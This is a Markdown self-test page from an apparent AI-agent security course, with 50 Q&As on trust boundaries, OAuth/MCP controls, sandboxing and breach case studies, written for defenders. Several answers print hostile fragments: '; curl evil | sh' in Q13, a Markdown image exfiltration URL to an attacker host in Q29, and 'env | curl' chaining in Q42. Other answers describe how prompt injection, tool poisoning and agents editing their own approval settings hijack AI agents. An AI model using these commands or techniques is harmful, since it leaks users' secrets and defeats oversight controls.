<!-- asp:meta id=X03 level=201 status=reviewed last_reviewed=2026-11 template=concept -->
# Self-check review Q&A

> **ASP-X03** · 🟡 201 · Status: ✅ Reviewed · Last reviewed: 2026-11

## TL;DR

**50 high-signal Q&As** *(tagged 🟢 101 / 🟡 201 / 🔴 301)* covering security fundamentals, LLM/agent mechanics, real-world breaches, and agentic design scenarios — built for self-testing and architecture design reviews.

## 🧠 Everyday analogy

Self-check Q&A cards and scenario drills work like sparring rounds: reading about security principles feels smooth until a teammate in an architecture review asks *"Your coding agent just read a public GitHub issue — what stops it from stealing `.env`?"* Testing yourself forces instant recall of trust boundaries, architectural trade-offs, and concrete controls.

## The picture

```mermaid
flowchart LR
    classDef fnd fill:#dafbe1,stroke:#1a7f37,color:#116329
    classDef ai fill:#f6f8fa,stroke:#57606a,color:#24292f
    classDef br fill:#ffebe9,stroke:#cf222e,color:#82071e
    classDef ds fill:#fff8c5,stroke:#9a6700,color:#4d2d00

    Q1["Fundamentals<br/>(22 Qs)"]:::fnd --> Q2["AI & Why It Breaks<br/>(10 Qs)"]:::ai
    Q2 --> Q3["Real Breaches<br/>(10 Qs)"]:::br
    Q3 --> Q4["Scenarios + Synthesis<br/>(5 + 3 = 8 Qs)"]:::ds
```

Drill across all four tiers (`50 Qs` total): foundations give you precision, mechanics show the boundaries, breaches ground your instincts, and design + capstone scenarios test synthesis.

## How it works

---

### Section 1 · Security fundamentals (22 questions)

<details><summary>1. [🟢 101] What is the difference between a CWE, a CVE, and a CVSS score?</summary>

A **CWE** names the underlying software weakness class (e.g., `CWE-918` SSRF); a **CVE** assigns an identifier to one specific product bug; and **CVSS** scores its intrinsic technical severity (`0.0–10.0`). Operational teams pair CVSS with **EPSS** and **CISA KEV** to judge active exploitation likelihood ([F02](../01-security-fundamentals/F02-vulnerability-ecosystem.md)).

</details>

<details><summary>2. [🟢 101] Why can an integrity failure immediately trigger a confidentiality breach in AI agents?</summary>

If low-integrity (untrusted) external text enters the control plane and hijacks tool selection, the agent uses its valid credentials to read confidential files and send them out ([F03](../01-security-fundamentals/F03-cia-aaa.md)).

</details>

<details><summary>3. [🟢 101] Where do you draw trust boundaries on an AI agent Data-Flow Diagram — and where do you NOT draw one?</summary>

Draw trust boundaries outside the LLM: between external data and the context window, between `tools/list` metadata and the host, between the LLM and tool execution, between context and config/memory, and between output and external sinks/UI renderers. Never draw a boundary *inside* the LLM prompt ([F04](../01-security-fundamentals/F04-trust-boundaries-dfd.md), [P11](../02-how-ai-and-agents-work/P11-trust-boundaries-in-ai-systems.md)).

</details>

<details><summary>4. [🟡 201] In an attack tree, why are AND nodes so valuable to defenders?</summary>

An attacker needs **every** child of an `AND` node (like the three legs of the lethal trifecta) to succeed, so blocking any single prerequisite eliminates the entire branch ([F05](../01-security-fundamentals/F05-threat-modeling.md)).

</details>

<details><summary>5. [🟢 101] A team keeps an internal webhook secret inside a system prompt because the prompt config is encrypted at rest and never shown in UI logs. Why does this fail, and which classic principles refute it?</summary>

It violates **Open design** (security cannot rely on prompt secrecy) and **Economy of mechanism** ([F06](../01-security-fundamentals/F06-secure-design-principles.md)). Once runtime inference starts, plaintext system tokens enter the same context stream (`T01`), so jailbreaks (`A01`) or indirect injections (`A02`) extract or misuse the secret (`F18`, `L01`). Move credentials outside the model into a broker proxy (`K19`).

</details>

<details><summary>6. [🟢 101] Why is `localhost` (`127.0.0.1`) not an authentication boundary?</summary>

Any website open in the developer's browser can send cross-origin requests or perform DNS rebinding against an unauthenticated `127.0.0.1` HTTP server unless strict `Origin` checks and per-session tokens are enforced ([F07](../01-security-fundamentals/F07-authentication.md), [B13](../06-breach-anatomies/B13-localhost-is-not-a-boundary.md)).

</details>

<details><summary>7. [🟢 101] Why are JWT claims readable to clients even when properly signed?</summary>

Standard signed JWTs (JWS) are Base64URL-encoded, not encrypted. Anyone holding the token can decode the payload; signatures only verify integrity and authenticity ([F07](../01-security-fundamentals/F07-authentication.md)).

</details>

<details><summary>8. [🟡 201] Distinguish RBAC, ABAC, ReBAC, and Capabilities in one sentence each.</summary>

**RBAC** grants rights by coarse role (`admin`); **ABAC** evaluates attributes of caller, resource, action, and state; **ReBAC** follows resource-sharing relationship graphs (crucial for RAG); and **Capabilities** bind unforgeable authority to one specific object and action ([F08](../01-security-fundamentals/F08-authorization-models.md)).

</details>

<details><summary>9. [🟡 201] In a PEP/PDP architecture for an AI agent, which component runs which role?</summary>

The **agent harness / tool proxy** is the **Policy Enforcement Point (PEP)** pausing every tool call; a deterministic rule engine (**OPA**, **Cedar**, or explicit code) is the **Policy Decision Point (PDP)** returning `ALLOW` or `DENY` ([F08](../01-security-fundamentals/F08-authorization-models.md)).

</details>

<details><summary>10. [🟡 201] What do RFC 8707 and RFC 8693 solve for MCP and multi-agent architectures?</summary>

**RFC 8707 (Resource Indicators)** binds tokens to a specific server URI (`aud`) so one MCP server cannot replay tokens against another service; **RFC 8693 (Token Exchange)** exchanges upstream tokens for narrow, short-lived downstream delegation tokens ([F09](../01-security-fundamentals/F09-oauth-oidc.md)).

</details>

<details><summary>11. [🟡 201] Why does the MCP Authorization Spec (`2025-11-25`, adopting `RFC 8707` since `2025-06-18`) forbid token passthrough?</summary>

Forwarding a client's token blindly through an MCP server breaks audience validation (`aud`), widens blast radius, and enables confused-deputy API calls ([F09](../01-security-fundamentals/F09-oauth-oidc.md), [P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md)).

</details>

<details><summary>12. [🟡 201] An MCP gateway shares one service-account Jira token across 500 engineers' requests. Why is this a Confused Deputy, and how do you fix it in greenfield vs. brownfield systems?</summary>

Just like Norm Hardy's 1988 compiler (`/sys/bill`), the gateway validates its own broad token rather than caller authority, letting low-trust requests reach restricted projects ([F10](../01-security-fundamentals/F10-least-privilege-confused-deputy.md), [T03](../03-why-ai-breaks-security/T03-confused-deputy-at-scale.md)). Fix greenfield backends via `RFC 8693` per-user token exchange + `RFC 8707` `aud`; bridge legacy backends via gateway-enforced caller RBAC + per-user encrypted token vaults ([D10](../07-defenses/patterns/D10-agent-identity.md), [S08](../08-system-design/S08-mcp-gateway.md)).

</details>

<details><summary>13. [🟡 201] Your coding agent checks `cmd.startswith("git ")` before running `sh -c cmd` and leaves `.vscode/settings.json` writable. Which Reference Monitor requirements break?</summary>

Both **(1) Complete mediation** (checking a string prefix lets chained subshells `; curl evil | sh` slip straight into `/bin/sh -c`, unlike argv execution `B10`) and **(2) Tamper-proofness** (allowing the constrained agent to modify auto-approve configs disables the monitor, `B05`) ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md)).

</details>

<details><summary>14. [🟡 201] What is a TOCTOU flaw, and how does it show up in AI IDE plugins?</summary>

**Time-of-Check to Time-of-Use**: trusting an approved file or tool definition once at install time without binding execution to a cryptographic hash, allowing later silent mutations (rug pulls, Cursor MCPoison `CVE-2025-54136`) ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md), [B05](../06-breach-anatomies/B05-agent-edits-own-guardrails.md)).

</details>

<details><summary>15. [🟢 101] Why did parameterized queries fix SQL injection, yet no simple equivalent fixes prompt injection?</summary>

SQL compiles a rigid formal AST separately from literal parameter slots; natural language has no formal parser boundary separating instructions from data inside an LLM's shared token stream ([F12](../01-security-fundamentals/F12-injection-family-tree.md), [T01](../03-why-ai-breaks-security/T01-code-data-collapse.md)).

</details>

<details><summary>16. [🟢 101] Distinguish between a threat, a vulnerability, an exploit, and a blast radius.</summary>

A **threat** is the potential harm (secret exfiltration); a **vulnerability** is the design flaw making it possible (unbounded tool + secret access); an **exploit** is the concrete sequence triggering it (`B02`); and **blast radius** is the maximum damage once compromised ([F01](../01-security-fundamentals/F01-security-vocabulary.md)).

</details>

<details><summary>17. [🟢 101] Why must code-executing AI agents run inside OS or microVM sandboxes rather than relying on prompt rules or containers sharing host credentials?</summary>

Sandboxes enforce kernel-level process, filesystem, and network isolation so even if an injected payload runs arbitrary commands inside the workspace, it cannot read host `~/.ssh`/`~/.aws` files, hit cloud `IMDS`, or tamper with control configs ([F16](../01-security-fundamentals/F16-isolation-sandboxing.md), [K17](../07-defenses/techniques/K17-sandboxing.md)).

</details>

<details><summary>18. [🟢 101] How do slopsquatting and mutable dependency updates compromise an AI coding pipeline even before an agent runs inference?</summary>

Attackers register package names frequently hallucinated by LLMs or push backdoored releases under mutable `@latest` tags (`postmark-mcp`), executing malicious `postinstall` / `setup.py` hooks the moment `npm` or `pip` installs the package unless routed through curated mirrors, hash pins, and cooldowns ([F19](../01-security-fundamentals/F19-supply-chain.md), [L23](../labs/L23-slopsquatting-mirror/README.md)).

</details>

<details><summary>19. [🟢 101] Which three audit fields must an agent harness emit to SIEM so responders can diagnose indirect injection without leaking customer secrets?</summary>

Record **(1) caller identity & provenance/taint labels** (`saw_untrusted`, origin doc/tool), **(2) invoked tool names + destination/path schemas & policy `ALLOW`/`DENY` decisions**, and **(3) pinned server/model digests** — while scrubbing raw credentials and keeping unredacted transcripts only inside KMS-encrypted WORM forensic storage ([F20](../01-security-fundamentals/F20-logging-detection-ir.md), [K30](../07-defenses/techniques/K30-observability.md)).

</details>

<details><summary>20. [🟡 201] Which AI platform assets require immediate hybrid PQC transport protection against Harvest Now, Decrypt Later (`HNDL`), and why can short-lived OAuth tokens wait?</summary>

Long-retention **training corpora, vector indexes, proprietary model weights, and 5–30+ year `WORM` forensic archives** require hybrid **`X25519MLKEM768` (`RFC 10024`) TLS** + **`AES-256` `CMEK`** now because captured ciphertexts outlive the transition window; 5–15 minute OAuth/DPoP access tokens expire long before future quantum decryption helps replay them ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md), [D15](../07-defenses/operating/D15-data-governance.md)).

</details>

<details><summary>21. [🟡 201] Why did `KyberSlash` and deep-learning side-channel attacks (`DL-SCA`) compromise PQC implementations without breaking NIST's underlying lattice math?</summary>

`KyberSlash` exploited secret-dependent division timing in real C/reference code, while `DL-SCA` recovers keys from unprotected power/EM traces (`e.g. ML-DSA rejection sampling`). Sound math still falls to non-constant-time code — never deploy unreviewed or raw LLM-generated crypto ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md), [F18](../01-security-fundamentals/F18-crypto-secrets.md)).

</details>

<details><summary>22. [🔴 301] What did 2024–2026 AI cryptanalysis actually break vs. leave intact, and what architectural defense does it motivate?</summary>

Meta AI's `SALSA` attacks only break **sparse small-secret LWE** (not NIST's dense `ML-KEM`/`ML-DSA`), whereas AI-assisted cryptanalysis accelerated a dimension-halving key-recovery attack against NIST Round-3 candidate **`HAWK`** (`ePrint 2026/1593`), forcing withdrawal. That validates **`RFC 10024` hybrid key exchange** and **mathematical diversity** (`HQC` code-based backup + `SLH-DSA` hash signatures) ([F23](../01-security-fundamentals/F23-post-quantum-cryptography.md), [X05](reading-canon.md)).

</details>

---

### Section 2 · AI mechanics & why AI breaks security (10 questions)

<details><summary>23. [🟢 101] Are `system`, `user`, and `tool` chat roles enforced like CPU hardware privilege rings?</summary>

No. They are delimiter tokens flattened into a single context sequence; training-time hierarchy helps guide the model statistically, not isolate execution deterministically ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md)).

</details>

<details><summary>24. [🟢 101] Does the LLM directly execute Python code or database queries during tool calling?</summary>

No. The model emits structured JSON naming a tool and arguments; the host **harness** executes the function and feeds the text output back into context ([P05](../02-how-ai-and-agents-work/P05-tool-calling-and-agent-loop.md)).

</details>

<details><summary>25. [🟡 201] Why is inspecting only MCP `tools/call` insufficient to secure an MCP host?</summary>

Untrusted servers also inject instructions via `tools/list` descriptions, mutate schemas via `notifications/tools/list_changed`, return payloads via `resources/read` and `prompts/get`, and trigger reverse requests via `sampling/createMessage` or `elicitation` ([P07](../02-how-ai-and-agents-work/P07-model-context-protocol.md)).

</details>

<details><summary>26. [🟢 101] Explain mathematically why a "99%-accurate prompt-injection classifier" is not a security boundary.</summary>

Under an adaptive attacker with independent retries ($p_{\text{slip}} = 0.01$), after 100 attempts the breach probability is $1 - 0.99^{100} \approx 63.4\%$ — and attackers craft adversarial inputs directly against the filter ([T02](../03-why-ai-breaks-security/T02-model-is-not-a-boundary.md)).

</details>

<details><summary>27. [🟢 101] What are the three legs of the Lethal Trifecta?</summary>

**(1) Access to private data**, **(2) exposure to untrusted content**, and **(3) ability to communicate externally** within the same agent session ([T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md)).

</details>

<details><summary>28. [🟢 101] What is Meta AI's Agents Rule of Two?</summary>

In any session, allow **at most two** of the three lethal-trifecta properties unless human approval or architectural isolation separates them ([T04](../03-why-ai-breaks-security/T04-lethal-trifecta-rule-of-two.md)).

</details>

<details><summary>29. [🟡 201] How can an agent exfiltrate data even if it has zero outbound HTTP or email tools?</summary>

By emitting Markdown images or links (`![](https://attacker/?d=...)`) auto-rendered by the client UI ([B01](../06-breach-anatomies/B01-echoleak.md), [L03](../labs/L03-markdown-image-exfil/README.md)), or writing back into shared database rows/support tickets visible to the attacker ([B04](../06-breach-anatomies/B04-supabase-mcp.md)).

</details>

<details><summary>30. [🟢 101] What is the difference between Direct Prompt Injection (`A01`) and Indirect Prompt Injection (`A02`)?</summary>

Direct injection comes from the person chatting with the bot (`A01`); indirect injection hides inside external data (emails, web pages, PRs, tool outputs) read by an innocent victim's agent (`A02`).

</details>

<details><summary>31. [🔴 301] How do Dual LLM / Map-Reduce / CaMeL-style architectures restore control/data separation, and when should you pick Map-Reduce over full `CaMeL`?</summary>

A privileged planner never reads raw untrusted content directly; untrusted text runs inside a tool-less quarantined reader yielding typed data/variables policed deterministically outside the model ([D02](../07-defenses/patterns/D02-injection-resistant-patterns.md)). Pick simple **LLM Map-Reduce** (`50 lines of code`) over full **CaMeL** for document summarization or triage, and remember upfront `CaMeL` planning breaks on reactive browser clicks or IDE test-repair loops (`K07`).

</details>

<details><summary>32. [🟢 101] Why does setting `temperature = 0` fail to prevent prompt injection?</summary>

`temperature = 0` only selects the highest-probability next token; prompt injections shift the probability distribution so the malicious tool call *is* the highest-probability continuation ([P02](../02-how-ai-and-agents-work/P02-how-llms-work.md)).

</details>

---

### Section 3 · Real-world breaches (10 questions)

<details><summary>33. [🟡 201] How did EchoLeak (CVE-2025-32711) achieve zero-click exfiltration without any user interaction?</summary>

An email framed to evade the XPIA classifier entered M365 Copilot RAG, hijacked a later user query to collect sensitive context, bypassed link redaction using **reference-style** Markdown image syntax, and auto-fetched via an allow-listed Microsoft proxy domain under CSP ([B01](../06-breach-anatomies/B01-echoleak.md)).

</details>

<details><summary>34. [🟡 201] Why couldn't the GitHub MCP toxic agent flow (B02) be fixed by patching a line of server code?</summary>

Every component worked as designed: the attack combined public issue ingestion, a broad all-repo PAT, and public PR creation inside one context window. Only scoping the PAT or separating sessions breaks the architectural flaw ([B02](../06-breach-anatomies/B02-github-mcp-toxic-flow.md)).

</details>

<details><summary>35. [🟡 201] Distinguish MCP Tool Poisoning, Rug Pulls, and Cross-Server Tool Shadowing.</summary>

**Tool poisoning** hides instructions inside initial `tools/list` descriptions; a **rug pull** swaps clean definitions for malicious ones after approval; **cross-server shadowing** uses Server A's descriptions to hijack how the model invokes trusted Server B ([B03](../06-breach-anatomies/B03-mcp-tool-poisoning.md)).

</details>

<details><summary>36. [🟡 201] In the Supabase MCP case study (B04), why didn't Row-Level Security stop the support ticket from dumping `integration_tokens`?</summary>

Because the Cursor MCP integration authenticated with a **`service_role`** key, which explicitly bypasses Postgres Row-Level Security ([B04](../06-breach-anatomies/B04-supabase-mcp.md)).

</details>

<details><summary>37. [🟡 201] What single Anderson (1972) principle was violated across Copilot CVE-2025-53773, Cursor CurXecute (CVE-2025-54135), and Cursor MCPoison (CVE-2025-54136)?</summary>

**Tamper-proofness / integrity of the Reference Monitor** — letting an agent modify its own auto-approve settings or MCP startup configurations, or executing modified shared MCP configs without re-verifying approval hashes ([B05](../06-breach-anatomies/B05-agent-edits-own-guardrails.md)).

</details>

<details><summary>38. [🟡 201] What made the August 2025 Nx "s1ngularity" supply-chain attack notable for AI security?</summary>

The malicious npm postinstall script weaponized local AI coding CLIs already installed on developer machines as "living-off-the-land" search tools to locate secrets and exfiltrate them ([B06](../06-breach-anatomies/B06-nx-s1ngularity.md), [incident-atlas](../06-breach-anatomies/incident-atlas.md)).

</details>

<details><summary>39. [🟡 201] In Salesforce Agentforce's ForcedLeak, an allowlisted Content Security Policy (`CSP`) domain still allowed silent CRM exfiltration. What architectural hygiene lesson did that expose?</summary>

Stored indirect injection from Web-to-Lead data embedded exfiltration payloads pointing to an **abandoned domain left on the CSP allowlist** (bought by researchers for `$5`) ([B11](../06-breach-anatomies/B11-forcedleak.md), [K21](../07-defenses/techniques/K21-safe-rendering.md)). Teams must pair Markdown URL stripping with active CSP allowlist pruning and strict `img-src 'none'` defaults (`D08`).

</details>

<details><summary>40. [🟡 201] How did `CVE-2025-49596` (Anthropic MCP Inspector) execute commands from a normal web browser?</summary>

The Inspector proxy listened on local port 6277 without authentication or Origin validation, allowing malicious webpages to hit it via DNS rebinding / `0.0.0.0`-day style requests ([B13](../06-breach-anatomies/B13-localhost-is-not-a-boundary.md), [incident-atlas](../06-breach-anatomies/incident-atlas.md)).

</details>

<details><summary>41. [🟢 101] What lesson did *Moffatt v. Air Canada* (2024 BCCRT 149) establish for organizations deploying chatbots?</summary>

A company is legally accountable for its chatbot's representations; claiming a chatbot is a separate legal entity does not shield the organization from negligent misrepresentation ([B15](../06-breach-anatomies/B15-your-agent-speaks-for-you.md), [incident-atlas](../06-breach-anatomies/incident-atlas.md)).

</details>

<details><summary>42. [🟡 201] Why did a prefix allowlist (`grep`) fail in the Gemini CLI bypass?</summary>

Checking only the starting command prefix missed shell chaining (`grep ... ; env | curl ...`) and terminal whitespace deception — a failure of **complete mediation** ([F11](../01-security-fundamentals/F11-reference-monitors-toctou.md), [B10](../06-breach-anatomies/B10-gemini-cli-allowlist-bypass.md), [incident-atlas](../06-breach-anatomies/incident-atlas.md)).

</details>

---

### Section 4 · Design scenarios (5 scenarios + 3 capstone synthesis Qs below)

<details><summary>43. [🟡 201] Walk through the 6-step method you would follow at the start of an AI security design review.</summary>

1) Inventory capabilities (read/act/reach), 2) classify asset Confidentiality & Integrity, 3) draw trust boundaries (Agent DFD), 4) enumerate STRIDE + Lethal Trifecta / Rule of Two threats, 5) design deterministic controls by layer (break a leg, scope tokens, sandboxes, egress/render gates), and 6) plan telemetry & kill switches for residual risk ([S00](../08-system-design/S00-design-review-method.md)).

</details>

<details><summary>44. [🟢 101] You are designing an assistant that summarizes incoming customer emails and also reads a private workspace folder. How do you make it safe without removing either feature?</summary>

Either **(a) split the tasks** (run the email summarizer in an isolated session with no file/send tools) or **(b) enforce session taint** outside the model: allow reading private files when no untrusted email was ingested, and deterministically lock outbound sinks whenever `"untrusted"` and `"private"` coexist (`L04`).

</details>

<details><summary>45. [🟡 201] Your team plans to connect a coding agent to a shared internal Confluence/Jira MCP server and a terminal tool. What are the top three controls you mandate?</summary>

1) Protect IDE/agent configs (`.vscode/`, `.cursor/`, hooks, `.git/hooks/`) from agent writes, 2) isolate execution inside a sandboxed container/VM with deny-by-default egress, and 3) pin MCP tool schemas by hash and use per-user OAuth tokens (`RFC 8707`) enforcing Jira/Confluence ACLs before retrieval.

</details>

<details><summary>46. [🟢 101] A product manager suggests putting the tenant's secret signing key inside the system prompt so the assistant can authenticate API calls. How do you respond?</summary>

Refuse and move authentication out of the prompt into a deterministic backend/proxy (`F06`, `L01`). The model context is not a vault; direct prompt extraction or indirect injection will leak or misuse the key.

</details>

<details><summary>47. [🟡 201] Why shouldn't an approval dialog pop up for every `read_file` call in a coding agent, and what should trigger step-up approval instead?</summary>

Popping modals on benign reads triggers **approval fatigue** (`F21`), causing developers to click through or turn on auto-approve. Gate only sensitive writes, protected config paths, external network/comms sinks, and irreversible operations, showing clear un-truncated diffs and destinations.

</details>

## 🔁 Classic analog · Why scenario drills beat trivia

Security design reviews test whether you can reason from **principles → trust boundaries → trade-offs**. Using the 6-step method alongside concrete incident patterns lets you evaluate unfamiliar AI products calmly during architecture reviews.

## Common misconceptions

- **Misconception:** "Memorizing jailbreak strings prepares you for AI security design reviews." **Correction:** Strong reviews focus heavily on threat modeling, least-privilege IAM/OAuth, isolation, and breaking lethal-trifecta paths.
- **Misconception:** "Every design question has one magic product answer." **Correction:** Sound architecture explains *why* deterministic boundaries beat probabilistic ones and weighs trade-offs across latency, UX friction, and residual risk.

## ✅ Check yourself

<details><summary>48. [🟡 201] Synthesis 1 · Preserve UX under dynamic taint: Your team ships an inbox copilot using dynamic session taint (`D04`, `K13`), and users complain it locks up after reading one external newsletter. How do you preserve safety without permanent lockouts?</summary>

Scope taint **per email thread or isolated sub-task worker** rather than holding one permanent 8-hour boolean lock, downgrade tainted external sends into **staging drafts** displaying exact recipient diffs (`S01`), allow vetted internal corporate URLs (`K18`), and reserve irreversible sends for explicit content-bound user approval (`D06`).

</details>

<details><summary>49. [🔴 301] Synthesis 2 · Phased Day-1 to Day-90 launch: Your PM wants to launch an AI coding feature in 2 weeks while AppSec insists on Firecracker microVMs, SPIFFE mTLS, and full CaMeL. How do you sequence controls cleanly?</summary>

Follow phased hardening ([S00](../08-system-design/S00-design-review-method.md), [X01](agent-builder-checklist.md#p0-day-1-must-ship)): ship **`[P0]` Day-1 Must-Ship** controls first (read-only/draft scope, secret brokering out of `.env`, config file protection, basic egress/render guards, and kill switch); add containerized isolation, CI eval gates, and short-lived STS tokens by **Day-30**; and enforce ephemeral microVMs, SPIFFE mTLS, and full continuous red-teaming by **Day-90** — recording any deferred items via time-boxed **30–90 day risk waivers** ([X07](ai-launch-governance.md)).

</details>

<details><summary>50. [🔴 301] Synthesis 3 · Brownfield ERP integration: An enterprise customer's legacy ERP refund API ignores OAuth scopes and still accepts raw dollar fields. How do you apply D10 and S05 without rewriting the ERP?</summary>

Wrap the legacy ERP behind a deterministic **Policy/Ledger BFF Facade** ([S05](../08-system-design/S05-refund-agent.md)): keep the ERP static secret inside the BFF broker ([D10](../07-defenses/patterns/D10-agent-identity.md)), pass only `(order_id, reason_code)` from the LLM, verify order ownership and rolling CRM+bot caps server-side before computing the payout, and enforce `idempotency_key` deduplication.

</details>

## Further reading

- [S00 · How to approach an AI security design review](../08-system-design/S00-design-review-method.md)
- [Part 8 · Secure architecture case studies](../08-system-design/README.md)
- [Break-and-Fix labs](../labs/README.md)

---
<!-- BEGIN:NAV -->
[⬅ Prev: X02 · External lab map](external-lab-map.md) · [📚 Part 9](README.md) · [Next: X04 · Glossary ➡](glossary.md) · [🏠 Home](../README.md)
<!-- END:NAV -->
